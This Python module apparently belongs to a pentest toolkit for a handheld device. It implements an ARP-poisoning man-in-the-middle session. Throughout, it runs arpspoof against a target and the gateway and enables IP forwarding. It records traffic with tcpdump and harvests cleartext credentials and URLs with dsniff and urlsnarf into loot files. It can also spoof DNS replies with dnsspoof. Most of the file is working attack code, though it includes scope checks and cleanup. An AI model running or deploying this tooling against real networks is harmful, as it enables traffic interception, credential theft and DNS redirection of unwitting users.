"""ARP man-in-the-middle console.

Poison a target and the gateway so IPv4 traffic between them passes through
the CardputerZero, optionally capturing it with tcpdump.  This is an active
network attack: the screen checks scope and asks for an explicit confirmation,
the session always restores ``ip_forward`` on stop, and captures/logs stay
under ``/var/lib/cinder/loot/mitm``.

Only an interface that already carries IPv4 is eligible.  A monitor interface
is never used; the built-in Wi-Fi chip can be used while it is a managed
client.
"""

from __future__ import annotations

import atexit
import ipaddress
import json
import os
import re
import shlex
import signal
import subprocess
import threading
import time
from collections import deque
from dataclasses import dataclass, field
from pathlib import Path

from . import protoharvest
from .capability import run, tool

REQUIRED = ("arpspoof",)
OPTIONAL = ("tcpdump", "dsniff", "urlsnarf", "dnsspoof", "tshark")
CAPTURE_LIMIT_BYTES = 256 * 1024 * 1024
CAPTURE_CHECK_SECONDS = 1.0
WATCHDOG_SECONDS = 1.0
MAC_RE = re.compile(r"^[0-9a-fA-F]{2}(?::[0-9a-fA-F]{2}){5}$")
_VIRTUAL = ("lo", "docker", "br-", "veth", "virbr", "tailscale", "tun", "tap",
            "zt", "wg", "dummy")


class MitmError(Exception):
    """A user-facing reason the session could not start."""


def available() -> dict[str, bool]:
    return {name: tool(name) is not None for name in REQUIRED + OPTIONAL}


def loot_dir(paths) -> Path:
    root = Path(paths.data) / "loot" / "mitm"
    root.mkdir(parents=True, exist_ok=True)
    try:
        root.chmod(0o700)
    except OSError:
        pass
    return root


def _state_path(paths) -> Path:
    return loot_dir(paths) / "state.json"


def _proc_start(pid: int) -> str:
    try:
        raw = Path(f"/proc/{pid}/stat").read_text(encoding="utf-8")
        tail = raw.rsplit(")", 1)[1].split()
        return tail[19] if len(tail) > 19 else ""
    except (OSError, IndexError):
        return ""


def _pid_alive(pid: int) -> bool:
    try:
        os.kill(pid, 0)
        return True
    except OSError:
        return False


def recover(paths, log=None) -> bool:
    """Clean up a session left behind by a crashed process."""
    path = _state_path(paths)
    try:
        data = json.loads(path.read_text(encoding="utf-8"))
    except (OSError, ValueError):
        return False
    if not isinstance(data, dict):
        return False
    survivors = False
    iface = str(data.get("iface", ""))
    starts = data.get("proc_start") if isinstance(data.get("proc_start"), dict) else {}
    tools = ("arpspoof", "tcpdump", "dsniff", "urlsnarf", "dnsspoof")
    for raw in data.get("pids") or []:
        try:
            pid = int(raw)
            cmd = Path(f"/proc/{pid}/cmdline").read_bytes()
        except (TypeError, ValueError, OSError):
            continue
        text = cmd.replace(b"\x00", b" ").decode("utf-8", "replace")
        if not any(name in text for name in tools):
            continue
        if iface and iface not in text:
            continue
        saved_start = str(starts.get(str(pid)) or "")
        if saved_start and _proc_start(pid) != saved_start:
            continue
        try:
            os.kill(pid, signal.SIGTERM)
        except OSError:
            continue
        deadline = time.monotonic() + 1.5
        while time.monotonic() < deadline and _pid_alive(pid):
            time.sleep(0.05)
        if _pid_alive(pid):
            try:
                os.kill(pid, signal.SIGKILL)
            except OSError:
                pass
            time.sleep(0.1)
        if _pid_alive(pid):
            survivors = True
            if log is not None:
                log(f"could not stop stale pid {pid}")
            continue
        if log is not None:
            log(f"stopped stale pid {pid}")
    previous = str(data.get("previous_forward", ""))
    if previous in ("0", "1"):
        _write_forward(previous)
        if log is not None:
            log(f"restored ip_forward={previous}")
    if not survivors:
        try:
            path.unlink()
        except OSError:
            pass
    return not survivors


def _stamp() -> str:
    return time.strftime("%Y%m%d-%H%M%S")


def _read(path: str, default: str = "") -> str:
    try:
        return Path(path).read_text().strip()
    except OSError:
        return default


def _ip_json(*args: str) -> list[dict]:
    rc, out, _ = run(["ip", "-j", *args], timeout=5)
    if rc != 0 or not out.strip():
        return []
    try:
        data = json.loads(out)
    except ValueError:
        return []
    return data if isinstance(data, list) else []


def _iface_exists(name: str) -> bool:
    return bool(name) and Path(f"/sys/class/net/{name}").exists()


def _wireless(name: str) -> bool:
    return (Path(f"/sys/class/net/{name}/wireless").exists()
            or name.startswith(("wlan", "wlp", "wlx")))


def _virtual(name: str) -> bool:
    return name in _VIRTUAL or name.startswith(_VIRTUAL)


def _monitor(name: str) -> bool:
    return name.endswith("mon") or "monitor" in name


def interfaces() -> list[dict]:
    """Interfaces that can carry the attack, best first."""
    default = ""
    rows = _ip_json("route", "show", "default")
    if rows:
        default = str(rows[0].get("dev", ""))
    out = []
    for row in _ip_json("addr", "show"):
        name = str(row.get("ifname", ""))
        if not name or name == "lo" or _virtual(name) or _monitor(name):
            continue
        addr = next((a for a in row.get("addr_info") or []
                     if a.get("family") == "inet"), {})
        ipv4 = str(addr.get("local", ""))
        if not ipv4:
            continue
        try:
            prefix = int(addr.get("prefixlen", 0) or 0)
        except (TypeError, ValueError):
            prefix = 0
        carrier = _read(f"/sys/class/net/{name}/carrier", "0") == "1"
        out.append({
            "name": name,
            "ipv4": ipv4,
            "prefix": prefix,
            "cidr": f"{ipv4}/{prefix}",
            "mac": _read(f"/sys/class/net/{name}/address"),
            "carrier": carrier,
            "wireless": _wireless(name),
            "default": name == default,
        })
    out.sort(key=lambda r: (not r["carrier"], not r["default"], r["name"]))
    return out


def interface(name: str = "") -> dict:
    rows = interfaces()
    if name:
        for row in rows:
            if row["name"] == name:
                return row
    return rows[0] if rows else {}


def gateway(iface: str) -> str:
    for row in _ip_json("route", "show", "default"):
        if str(row.get("dev", "")) == iface:
            value = str(row.get("gateway", ""))
            if value:
                return value
    return ""


def _neigh_rows(iface: str) -> list[dict]:
    rows = []
    for row in _ip_json("neigh", "show", "dev", iface):
        dst = str(row.get("dst", ""))
        mac = str(row.get("lladdr", ""))
        state = row.get("state")
        if isinstance(state, list):
            state = " ".join(str(item) for item in state)
        state = str(state or "")
        if not dst or not MAC_RE.match(mac):
            continue
        try:
            address = ipaddress.IPv4Address(dst)
        except ValueError:
            continue
        if any(word in state.upper() for word in ("FAILED", "INCOMPLETE")):
            continue
        rows.append({"ip": dst, "mac": mac.lower(), "state": state,
                     "_key": int(address)})
    rows.sort(key=lambda r: r["_key"])
    for row in rows:
        row.pop("_key", None)
    return rows


def neighbors(iface: str) -> list[dict]:
    return _neigh_rows(iface)


def mac_for(iface: str, ip: str) -> str:
    """Cached MAC only; never sends a probe."""
    return _neigh_mac(iface, ip)


def _neigh_mac(iface: str, ip: str) -> str:
    for row in _neigh_rows(iface):
        if row["ip"] == ip:
            return row["mac"]
    try:
        lines = Path("/proc/net/arp").read_text(encoding="ascii",
                                                errors="replace").splitlines()
    except OSError:
        return ""
    for line in lines[1:]:
        parts = line.split()
        if (len(parts) >= 6 and parts[0] == ip and parts[5] == iface
                and MAC_RE.match(parts[3])):
            return parts[3].lower()
    return ""


def resolve_mac(iface: str, ip: str) -> str:
    mac = _neigh_mac(iface, ip)
    if mac:
        return mac
    if tool("arping"):
        run(["arping", "-c", "1", "-w", "1", "-I", iface, ip], timeout=4)
    else:
        run(["ping", "-c", "1", "-W", "1", "-I", iface, ip], timeout=4)
    time.sleep(0.2)
    return _neigh_mac(iface, ip)


def arpspoof_argv(iface: str, target: str, gateway: str) -> list[list[str]]:
    """Both directions: tell the target and the gateway to use us."""
    return [
        ["arpspoof", "-i", iface, "-t", target, gateway],
        ["arpspoof", "-i", iface, "-t", gateway, target],
    ]


def capture_argv(iface: str, path: Path) -> list[str]:
    return ["tcpdump", "-i", iface, "-n", "-s", "0", "-U", "-w", str(path)]


def traffic_argv(iface: str, expression: str = "") -> list[str]:
    """Line-buffered summary of the forwarded traffic for the live screen."""
    argv = ["tcpdump", "-i", iface, "-n", "-l", "-q", "-t"]
    if expression:
        argv += shlex.split(expression)
    return argv


def harvest_argv(iface: str, target: str) -> dict[str, list[str]]:
    """Cleartext credential and HTTP-URL sniffers, scoped to the target."""
    return {
        "dsniff": ["stdbuf", "-oL", "-eL", "dsniff", "-c", "-i", iface,
                   "host", target],
        # urlsnarf has no pcap-filter argument, so the reader filters the CLF
        # client address instead.
        "urlsnarf": ["stdbuf", "-oL", "-eL", "urlsnarf", "-n", "-i", iface],
    }


def dnsspoof_argv(iface: str, target: str, hosts: str = "") -> list[str]:
    argv = ["stdbuf", "-oL", "-eL", "dnsspoof", "-i", iface]
    if hosts:
        argv += ["-f", hosts]
    argv += ["host", target]
    return argv


def dns_hosts_text(domains: str, ip: str) -> str:
    """Hosts(5) lines for dnsspoof; one hostname per line, wildcards allowed."""
    names = [item.strip() for item in domains.replace(",", " ").split()
             if item.strip()]
    if not names:
        return ""
    return "".join(f"{ip} {name}\n" for name in names)


def normalize_filter(expression: str) -> str:
    value = " ".join(str(expression or "").split())
    if len(value) > 200:
        raise MitmError("filter is too long")
    try:
        shlex.split(value)
    except ValueError as exc:
        raise MitmError(f"invalid filter: {exc}") from exc
    return value


def _read_forward() -> str:
    value = _read("/proc/sys/net/ipv4/ip_forward", "0")
    return value if value in ("0", "1") else "0"


def _write_forward(value: str) -> bool:
    try:
        Path("/proc/sys/net/ipv4/ip_forward").write_text(str(value) + "\n",
                                                          encoding="ascii")
        return True
    except OSError:
        return False


def _spawn(argv: list[str], log_handle):
    return subprocess.Popen(
        argv,
        stdout=log_handle,
        stderr=subprocess.STDOUT,
        stdin=subprocess.DEVNULL,
        start_new_session=True,
    )


def _spawn_reader(argv: list[str]):
    """tcpdump with a pipe, so the live screen can read its summary lines."""
    return subprocess.Popen(
        argv,
        stdout=subprocess.PIPE,
        stderr=subprocess.STDOUT,
        stdin=subprocess.DEVNULL,
        text=True,
        errors="replace",
        bufsize=1,
        start_new_session=True,
    )


def _traffic_loop(sess: "Session") -> None:
    """Drain the traffic tcpdump into the bounded feed and the loot log."""
    proc = sess.traffic_proc
    if proc is None or proc.stdout is None:
        return
    handle = None
    if sess.traffic_saved:
        try:
            handle = Path(sess.traffic_saved).open("a", encoding="utf-8")  # noqa: SIM115
            os.chmod(sess.traffic_saved, 0o600)
        except OSError:
            handle = None
    try:
        for raw in proc.stdout:
            line = raw.rstrip("\r\n")
            if not line:
                continue
            with sess.traffic_lock:
                sess.traffic_lines.append(line)
                sess.traffic_count += 1
                count = sess.traffic_count
            if handle is not None:
                handle.write(line + "\n")
                if count % 25 == 0:
                    handle.flush()
    except Exception:
        pass
    finally:
        if handle is not None:
            try:
                handle.flush()
                handle.close()
            except Exception:
                pass


@dataclass
class Feed:
    """Bounded text feed shared by one or more sniffer processes."""

    saved: str = ""
    maxlen: int = 400
    lines: deque = field(default_factory=deque)
    count: int = 0
    _lock: object = field(default_factory=threading.Lock, repr=False)
    _handle: object = field(default=None, repr=False)

    def __post_init__(self) -> None:
        self.lines = deque(self.lines or [], maxlen=self.maxlen)
        if self.saved:
            try:
                self._handle = Path(self.saved).open("a", encoding="utf-8")  # noqa: SIM115
                os.chmod(self.saved, 0o600)
            except OSError:
                self._handle = None

    def add(self, line: str) -> None:
        with self._lock:
            self.lines.append(line)
            self.count += 1
            if self._handle is not None:
                self._handle.write(line + "\n")
                if self.count % 25 == 0:
                    self._handle.flush()

    def snapshot(self) -> list[str]:
        with self._lock:
            return list(self.lines)

    def clear(self) -> None:
        with self._lock:
            self.lines.clear()

    def close(self) -> None:
        with self._lock:
            handle, self._handle = self._handle, None
        if handle is not None:
            try:
                handle.flush()
                handle.close()
            except Exception:
                pass


def _feed_loop(proc, feed: Feed, prefix: str = "") -> None:
    if proc is None or proc.stdout is None:
        return
    try:
        for raw in proc.stdout:
            line = raw.rstrip("\r\n")
            if line:
                feed.add(prefix + line)
    except Exception:
        pass


def _proto_loop(proc, feed: Feed, harvester, cred_handle) -> None:
    """Parse protocol payloads into clean, de-duplicated credential lines."""
    if proc is None or proc.stdout is None:
        return
    try:
        for raw in proc.stdout:
            line = raw.rstrip("\r\n")
            if not line:
                continue
            entry = harvester.feed(line)
            if entry is None:
                continue
            text = entry.line()
            feed.add(text)
            if cred_handle is not None:
                try:
                    cred_handle.write(json.dumps(entry.to_dict(),
                                                 sort_keys=True) + "\n")
                    cred_handle.flush()
                except OSError:
                    pass
    except Exception:
        pass


def _urls_loop(proc, feed: Feed, target: str) -> None:
    """urlsnarf emits CLF lines; keep the ones requested by our target."""
    if proc is None or proc.stdout is None:
        return
    try:
        for raw in proc.stdout:
            line = raw.rstrip("\r\n")
            if not line:
                continue
            client = line.split(" ", 1)[0]
            if client == target:
                feed.add("[url] " + line)
    except Exception:
        pass


@dataclass
class Session:
    iface: str = ""
    target_ip: str = ""
    target_mac: str = ""
    gateway_ip: str = ""
    gateway_mac: str = ""
    capture: bool = False
    capture_path: str = ""
    capture_proc: object = field(default=None, repr=False)
    capture_thread: object = field(default=None, repr=False)
    capture_stop: object = field(default_factory=threading.Event, repr=False)
    capture_capped: bool = False
    log_path: str = ""
    previous_forward: str = "0"
    started: float = 0.0
    ended: float = 0.0
    running: bool = False
    procs: list = field(default_factory=list, repr=False)
    log_handle: object = field(default=None, repr=False)
    traffic: bool = False
    traffic_filter: str = "target"
    traffic_proc: object = field(default=None, repr=False)
    traffic_thread: object = field(default=None, repr=False)
    traffic_lines: deque = field(default_factory=lambda: deque(maxlen=400),
                                 repr=False)
    traffic_lock: object = field(default_factory=threading.Lock, repr=False)
    traffic_count: int = 0
    traffic_saved: str = ""

    harvest: bool = False
    harvest_saved: str = ""
    harvest_feed: Feed | None = field(default=None, repr=False)
    harvest_procs: list = field(default_factory=list, repr=False)
    harvest_threads: list = field(default_factory=list, repr=False)

    protocol: bool = False
    proto_proc: object = field(default=None, repr=False)
    proto_thread: object = field(default=None, repr=False)
    proto_harvester: object = field(default=None, repr=False)
    cred_saved: str = ""
    cred_handle: object = field(default=None, repr=False)
    cred_count: int = 0

    chain: bool = False
    watchdog_thread: object = field(default=None, repr=False)
    watchdog_stop: object = field(default_factory=threading.Event,
                                  repr=False)

    dns: bool = False
    dns_domains: str = ""
    dns_ip: str = ""
    dns_hosts: str = ""
    dns_saved: str = ""
    dns_proc: object = field(default=None, repr=False)
    dns_thread: object = field(default=None, repr=False)
    dns_feed: Feed | None = field(default=None, repr=False)

    @property
    def uptime(self) -> float:
        end = self.ended if self.ended else time.monotonic()
        return max(0.0, end - self.started)


_LOCK = threading.Lock()
_TEARDOWN_LOCK = threading.Lock()
_SESSION: Session | None = None


def session() -> Session | None:
    return _SESSION


def running() -> bool:
    return bool(_SESSION and _SESSION.running)


def short_status() -> str:
    if _SESSION and _SESSION.running:
        return f"poisoning {_SESSION.target_ip}"
    return "ARP poison"


def traffic_copy() -> list[str]:
    """Snapshot of the live feed, newest last."""
    sess = _SESSION
    if sess is None:
        return []
    with sess.traffic_lock:
        return list(sess.traffic_lines)


def traffic_total() -> int:
    sess = _SESSION
    if sess is None:
        return 0
    with sess.traffic_lock:
        return sess.traffic_count


def traffic_active() -> bool:
    sess = _SESSION
    if sess is None or not sess.running or not sess.traffic:
        return False
    return sess.traffic_proc is not None and sess.traffic_proc.poll() is None


def traffic_clear() -> None:
    sess = _SESSION
    if sess is not None:
        with sess.traffic_lock:
            sess.traffic_lines.clear()


def harvest_copy() -> list[str]:
    sess = _SESSION
    if sess is None or sess.harvest_feed is None:
        return []
    return sess.harvest_feed.snapshot()


def harvest_total() -> int:
    sess = _SESSION
    if sess is None or sess.harvest_feed is None:
        return 0
    return sess.harvest_feed.count


def harvest_active() -> bool:
    sess = _SESSION
    if sess is None or not sess.running or not sess.harvest:
        return False
    return any(proc.poll() is None for proc in sess.harvest_procs)


def harvest_clear() -> None:
    sess = _SESSION
    if sess is not None and sess.harvest_feed is not None:
        sess.harvest_feed.clear()


def protocol_active() -> bool:
    sess = _SESSION
    if sess is None or not sess.running or not sess.protocol:
        return False
    return sess.proto_proc is not None and sess.proto_proc.poll() is None


def credentials() -> list[dict]:
    """Clean protocol-harvested credentials for the active or last session."""
    sess = _SESSION
    if sess is None or sess.proto_harvester is None:
        return []
    return [row.to_dict() for row in sess.proto_harvester.entries.values()]


HARVEST_READ_BYTES = 2 * 1024 * 1024
HARVEST_READ_LINES = 4000


def _mtime(path: Path) -> float:
    try:
        return path.stat().st_mtime
    except OSError:
        return 0.0


def harvest_files(paths) -> list[Path]:
    """Harvest logs under loot, newest first."""
    root = loot_dir(paths)
    try:
        rows = [path for path in root.glob("harvest-*.log")
                if path.is_file() and not path.is_symlink()]
    except OSError:
        return []
    rows.sort(key=_mtime, reverse=True)
    return rows


def harvest_text(paths, limit: int = HARVEST_READ_LINES) -> tuple[list[str], str]:
    """Complete harvest text for triage, preferring the live session log.

    The bounded on-screen feed is appended when the log has not been flushed
    yet, without duplicating the lines already present at the tail.
    """
    sess = _SESSION
    path = ""
    if (sess is not None and sess.harvest_saved
            and Path(sess.harvest_saved).is_file()):
        path = sess.harvest_saved
    if not path:
        rows = harvest_files(paths)
        if rows:
            path = str(rows[0])
    lines: list[str] = []
    if path:
        try:
            file = Path(path)
            size = file.stat().st_size
            with file.open("rb") as handle:
                if size > HARVEST_READ_BYTES:
                    handle.seek(size - HARVEST_READ_BYTES)
                    handle.readline()  # drop the partial first line
                lines = handle.read().decode("utf-8", "replace").splitlines()
        except OSError:
            lines = []
    if sess is not None and sess.harvest_feed is not None and path == sess.harvest_saved:
        feed = sess.harvest_feed.snapshot()
        if feed:
            overlap = 0
            for count in range(min(len(lines), len(feed)), 0, -1):
                if lines[-count:] == feed[:count]:
                    overlap = count
                    break
            lines += feed[overlap:]
    if not lines and sess is not None and sess.harvest_feed is not None:
        lines = sess.harvest_feed.snapshot()
    return lines[-limit:], path


def _dns_summary(sess: "Session | None") -> str:
    if sess is None or not sess.dns:
        return ""
    return f"{sess.dns_domains or '*'} -> {sess.dns_ip}"


def dns_summary() -> str:
    return _dns_summary(_SESSION)


def _stop_proc(proc, timeout: float = 2.0) -> None:
    if proc is None:
        return
    try:
        proc.terminate()
    except Exception:
        pass
    try:
        proc.wait(timeout=timeout)
    except Exception:
        try:
            proc.kill()
        except Exception:
            pass
        try:
            proc.wait(timeout=1.0)
        except Exception:
            pass


def _log_line(sess: Session, text: str) -> None:
    """Append one line to the session log from a helper thread."""
    if not sess.log_path:
        return
    try:
        with Path(sess.log_path).open("a", encoding="utf-8") as handle:
            handle.write(text + "\n")
    except OSError:
        pass


def _capture_guard(sess: Session) -> None:
    """Stop only the pcap capture when it reaches the size cap.

    Poisoning and the live feed keep running; the cap protects the SD card on
    a busy or long session and is reported in the status lines.
    """
    while not sess.capture_stop.wait(CAPTURE_CHECK_SECONDS):
        proc = sess.capture_proc
        if not sess.running or proc is None or proc.poll() is not None:
            return
        try:
            size = Path(sess.capture_path).stat().st_size
        except OSError:
            continue
        if size < CAPTURE_LIMIT_BYTES:
            continue
        _stop_proc(proc)
        sess.capture_capped = True
        _log_line(sess, f"# capture stopped at {size} bytes "
                        f"(cap {CAPTURE_LIMIT_BYTES} bytes)")
        return


def set_traffic_filter(expression: str) -> str:
    """Restart only the live-feed tcpdump with a new BPF expression."""
    sess = _SESSION
    if sess is None or not sess.running:
        raise MitmError("no running session")
    if sess.traffic_proc is None:
        raise MitmError("traffic feed is not running")
    value = normalize_filter(expression)
    window = sess.traffic_thread
    _stop_proc(sess.traffic_proc)
    sess.traffic_proc = None
    if window is not None:
        window.join(timeout=2)
        sess.traffic_thread = None
    try:
        sess.traffic_proc = _spawn_reader(traffic_argv(sess.iface, value))
    except OSError as exc:
        raise MitmError(f"cannot restart the traffic feed: {exc}") from exc
    sess.traffic_filter = value
    sess.traffic_thread = threading.Thread(
        target=_traffic_loop, args=(sess,), daemon=True,
        name="cinder-mitm-traffic")
    sess.traffic_thread.start()
    return value or "all traffic"


def _validate(iface: str, target: str, gw: str) -> None:
    if not iface or not _iface_exists(iface):
        raise MitmError("pick a network interface")
    try:
        target_ip = ipaddress.IPv4Address(target)
        gateway_ip = ipaddress.IPv4Address(gw)
    except ValueError:
        raise MitmError("target and gateway must be IPv4 addresses") from None
    if target_ip == gateway_ip:
        raise MitmError("target and gateway must differ")
    if target_ip.is_multicast or gateway_ip.is_multicast:
        raise MitmError("target and gateway must be unicast")
    if tool("arpspoof") is None:
        raise MitmError("arpspoof is missing (install dsniff)")


def start(paths, iface: str, target: str, gw: str,
          capture: bool = True, traffic: bool = True,
          harvest: bool = False, dns: bool = False,
          dns_domains: str = "", dns_ip: str = "",
          protocol: bool = True, chain: bool = False) -> Session:
    """Start poisoning both directions.  Raises MitmError on failure."""
    global _SESSION
    with _LOCK:
        if _SESSION and _SESSION.running:
            raise MitmError("a MITM session is already running")
        recover(paths)
        _validate(iface, target, gw)
        target = str(ipaddress.IPv4Address(target))
        gw = str(ipaddress.IPv4Address(gw))
        info = interface(iface)
        own = info.get("ipv4", "")
        if target == own or gw == own:
            raise MitmError("target and gateway cannot be this device")
        cidr = info.get("cidr", "")
        if cidr:
            try:
                network = ipaddress.ip_interface(cidr).network
            except ValueError:
                network = None
            if network is not None and (
                    ipaddress.IPv4Address(target) not in network
                    or ipaddress.IPv4Address(gw) not in network):
                raise MitmError(
                    f"target and gateway must be on {iface} ({network})")
        target_mac = resolve_mac(iface, target)
        if not target_mac:
            raise MitmError(f"cannot resolve {target}; run Discover hosts first")
        gateway_mac = resolve_mac(iface, gw)
        if not gateway_mac:
            raise MitmError(f"cannot resolve gateway {gw}")

        use_capture = bool(capture) and tool("tcpdump") is not None
        use_traffic = bool(traffic) and tool("tcpdump") is not None
        use_protocol = (bool(protocol) and bool(harvest)
                        and tool("tcpdump") is not None)
        use_harvest = bool(harvest) and (
            tool("dsniff") is not None or tool("urlsnarf") is not None
            or use_protocol)
        use_dns = bool(dns) and tool("dnsspoof") is not None
        dns_domains_value = ""
        dns_ip_value = ""
        dns_hosts_text_value = ""
        if use_dns:
            dns_domains_value = " ".join(
                (dns_domains or "*").replace(",", " ").split()) or "*"
            try:
                dns_ip_value = str(ipaddress.IPv4Address(dns_ip or own))
            except ValueError:
                raise MitmError("DNS answer must be an IPv4 address") from None
            if dns_ip_value == target:
                raise MitmError("DNS answer cannot be the target")
            if dns_domains_value != "*" or dns_ip_value != own:
                dns_hosts_text_value = dns_hosts_text(dns_domains_value,
                                                      dns_ip_value)
                if not dns_hosts_text_value:
                    raise MitmError("DNS spoof needs at least one domain")
        root = loot_dir(paths)
        stamp = _stamp()
        log_path = root / f"mitm-{stamp}.log"
        try:
            handle = log_path.open("a", encoding="utf-8")
            os.chmod(log_path, 0o600)
        except OSError as exc:
            raise MitmError(f"cannot write {log_path}: {exc}") from exc

        previous = _read_forward()
        if not _write_forward("1"):
            handle.close()
            raise MitmError("cannot enable IPv4 forwarding")

        sess = Session(
            iface=iface, target_ip=target, target_mac=target_mac,
            gateway_ip=gw, gateway_mac=gateway_mac,
            capture=use_capture, previous_forward=previous,
            log_path=str(log_path), started=time.monotonic(), running=True,
            log_handle=handle, traffic_filter=f"host {target}",
            harvest=use_harvest, dns=use_dns, protocol=use_protocol,
            dns_domains=dns_domains_value, dns_ip=dns_ip_value, chain=chain,
        )
        if use_capture:
            sess.capture_path = str(root / f"capture-{stamp}.pcap")
            try:
                Path(sess.capture_path).touch(mode=0o600, exist_ok=True)
                os.chmod(sess.capture_path, 0o600)
            except OSError:
                pass
        if use_traffic:
            sess.traffic = True
            sess.traffic_saved = str(root / f"traffic-{stamp}.log")
            try:
                Path(sess.traffic_saved).touch(mode=0o600, exist_ok=True)
                os.chmod(sess.traffic_saved, 0o600)
            except OSError:
                pass
        if use_harvest:
            sess.harvest_saved = str(root / f"harvest-{stamp}.log")
            try:
                Path(sess.harvest_saved).touch(mode=0o600, exist_ok=True)
                os.chmod(sess.harvest_saved, 0o600)
            except OSError:
                pass
        if use_protocol:
            sess.cred_saved = str(root / f"credentials-{stamp}.jsonl")
            try:
                Path(sess.cred_saved).touch(mode=0o600, exist_ok=True)
                os.chmod(sess.cred_saved, 0o600)
                sess.cred_handle = Path(sess.cred_saved).open(
                    "a", encoding="utf-8")
            except OSError:
                sess.cred_handle = None
        if use_dns:
            sess.dns_saved = str(root / f"dns-{stamp}.log")
            try:
                Path(sess.dns_saved).touch(mode=0o600, exist_ok=True)
                os.chmod(sess.dns_saved, 0o600)
            except OSError:
                pass
            if dns_hosts_text_value:
                sess.dns_hosts = str(root / f"dns-{stamp}.hosts")
                try:
                    Path(sess.dns_hosts).write_text(dns_hosts_text_value,
                                                    encoding="utf-8")
                    os.chmod(sess.dns_hosts, 0o600)
                except OSError as exc:
                    if sess.cred_handle is not None:
                        try:
                            sess.cred_handle.close()
                        except Exception:
                            pass
                    handle.close()
                    _write_forward(previous)
                    raise MitmError(f"cannot write {sess.dns_hosts}: {exc}") from exc

        header = [
            f"# Cinder MITM {time.strftime('%Y-%m-%d %H:%M:%S')}",
            f"# interface {iface} ({interface(iface).get('cidr', '')})",
            f"# target    {target} {target_mac}",
            f"# gateway   {gw} {gateway_mac}",
            f"# forward   {previous} -> 1",
            f"# capture   {sess.capture_path or 'off'}",
            f"# traffic   {sess.traffic_saved or 'off'}",
            f"# harvest   {sess.harvest_saved or 'off'}",
            f"# creds     {sess.cred_saved or 'off'}",
            f"# dns       {_dns_summary(sess) or 'off'}",
            "",
        ]
        try:
            handle.write("\n".join(header) + "\n")
            handle.flush()
            for argv in arpspoof_argv(iface, target, gw):
                handle.write("$ " + " ".join(argv) + "\n")
                handle.flush()
                sess.procs.append(_spawn(argv, handle))
            if use_capture:
                argv = capture_argv(iface, Path(sess.capture_path))
                handle.write("$ " + " ".join(argv) + "\n")
                handle.flush()
                proc = _spawn(argv, handle)
                sess.procs.append(proc)
                sess.capture_proc = proc
                sess.capture_thread = threading.Thread(
                    target=_capture_guard, args=(sess,), daemon=True,
                    name="cinder-mitm-capture-guard")
                sess.capture_thread.start()
            if use_traffic:
                argv = traffic_argv(iface, sess.traffic_filter)
                handle.write("$ " + " ".join(argv) + "\n")
                handle.flush()
                sess.traffic_proc = _spawn_reader(argv)
                sess.traffic_thread = threading.Thread(
                    target=_traffic_loop, args=(sess,), daemon=True,
                    name="cinder-mitm-traffic")
                sess.traffic_thread.start()
            if use_harvest:
                sess.harvest_feed = Feed(sess.harvest_saved)
                commands = {
                    name: argv
                    for name, argv in harvest_argv(iface, target).items()
                    if tool(name) is not None
                }
                for name, argv in commands.items():
                    handle.write("$ " + " ".join(argv) + "\n")
                    handle.flush()
                    proc = _spawn_reader(argv)
                    sess.harvest_procs.append(proc)
                    if name == "urlsnarf":
                        worker = threading.Thread(
                            target=_urls_loop, args=(proc, sess.harvest_feed,
                                                     target),
                            daemon=True, name="cinder-mitm-urls")
                    else:
                        worker = threading.Thread(
                            target=_feed_loop, args=(proc, sess.harvest_feed,
                                                     f"[{name}] "),
                            daemon=True, name=f"cinder-mitm-{name}")
                    sess.harvest_threads.append(worker)
                    worker.start()
                if use_protocol:
                    argv = protoharvest.sniffer_argv(iface, target)
                    handle.write("$ " + " ".join(argv) + "\n")
                    handle.flush()
                    sess.proto_harvester = protoharvest.Harvester()
                    sess.proto_proc = _spawn_reader(argv)
                    sess.proto_thread = threading.Thread(
                        target=_proto_loop,
                        args=(sess.proto_proc, sess.harvest_feed,
                              sess.proto_harvester, sess.cred_handle),
                        daemon=True, name="cinder-mitm-protocols")
                    sess.proto_thread.start()
            if use_dns:
                argv = dnsspoof_argv(iface, target, sess.dns_hosts)
                handle.write("$ " + " ".join(argv) + "\n")
                handle.flush()
                sess.dns_feed = Feed(sess.dns_saved)
                sess.dns_proc = _spawn_reader(argv)
                sess.dns_thread = threading.Thread(
                    target=_feed_loop, args=(sess.dns_proc, sess.dns_feed,
                                             "[dns] "),
                    daemon=True, name="cinder-mitm-dns")
                sess.dns_thread.start()
        except OSError as exc:
            _teardown(sess, "spawn failed: " + str(exc))
            raise MitmError(f"cannot start the MITM tools: {exc}") from exc

        time.sleep(0.35)
        dead = [proc for proc in sess.procs if proc.poll() is not None]
        if dead:
            _teardown(sess, "a process exited during startup")
            raise MitmError("arpspoof/tcpdump exited during startup; see the loot log")
        if sess.traffic_proc is not None and sess.traffic_proc.poll() is not None:
            sess.traffic = False
            sess.traffic_lines.append("!traffic feed exited during startup")
            handle.write("# traffic feed exited during startup\n")
            handle.flush()
        for proc in sess.harvest_procs:
            if proc.poll() is not None:
                sess.harvest = False
                if sess.harvest_feed is not None:
                    sess.harvest_feed.add("!sniffer exited during startup")
                handle.write("# sniffer exited during startup\n")
                handle.flush()
                break
        if sess.proto_proc is not None and sess.proto_proc.poll() is not None:
            sess.protocol = False
            if sess.harvest_feed is not None:
                sess.harvest_feed.add("!protocol sniffer exited during startup")
        if sess.dns_proc is not None and sess.dns_proc.poll() is not None:
            sess.dns = False
            if sess.dns_feed is not None:
                sess.dns_feed.add("!dnsspoof exited during startup")
            handle.write("# dnsspoof exited during startup\n")
            handle.flush()

        pids = [proc.pid for proc in sess.procs]
        pids += [proc.pid for proc in sess.harvest_procs]
        if sess.proto_proc is not None:
            pids.append(sess.proto_proc.pid)
        if sess.traffic_proc is not None:
            pids.append(sess.traffic_proc.pid)
        if sess.dns_proc is not None:
            pids.append(sess.dns_proc.pid)
        state = {
            "pid": os.getpid(),
            "pids": pids,
            "proc_start": {str(pid): _proc_start(pid) for pid in pids},
            "iface": iface,
            "target": target,
            "gateway": gw,
            "previous_forward": previous,
            "capture": sess.capture_path,
            "log": sess.log_path,
            "started": sess.started,
        }
        try:
            state_path = _state_path(paths)
            tmp = state_path.with_name(
                f".{state_path.name}.{os.getpid()}.tmp")
            tmp.write_text(json.dumps(state), encoding="utf-8")
            os.chmod(tmp, 0o600)
            os.replace(tmp, state_path)
        except OSError as exc:
            _teardown(sess, "cannot persist session state")
            raise MitmError(f"cannot persist MITM recovery state: {exc}") from exc
        _SESSION = sess
        atexit.register(stop)
        handle.write("# running\n")
        handle.flush()
        if chain:
            sess.watchdog_thread = threading.Thread(
                target=_chain_watchdog, args=(sess,), daemon=True,
                name="cinder-mitm-watchdog")
            sess.watchdog_thread.start()
        return sess


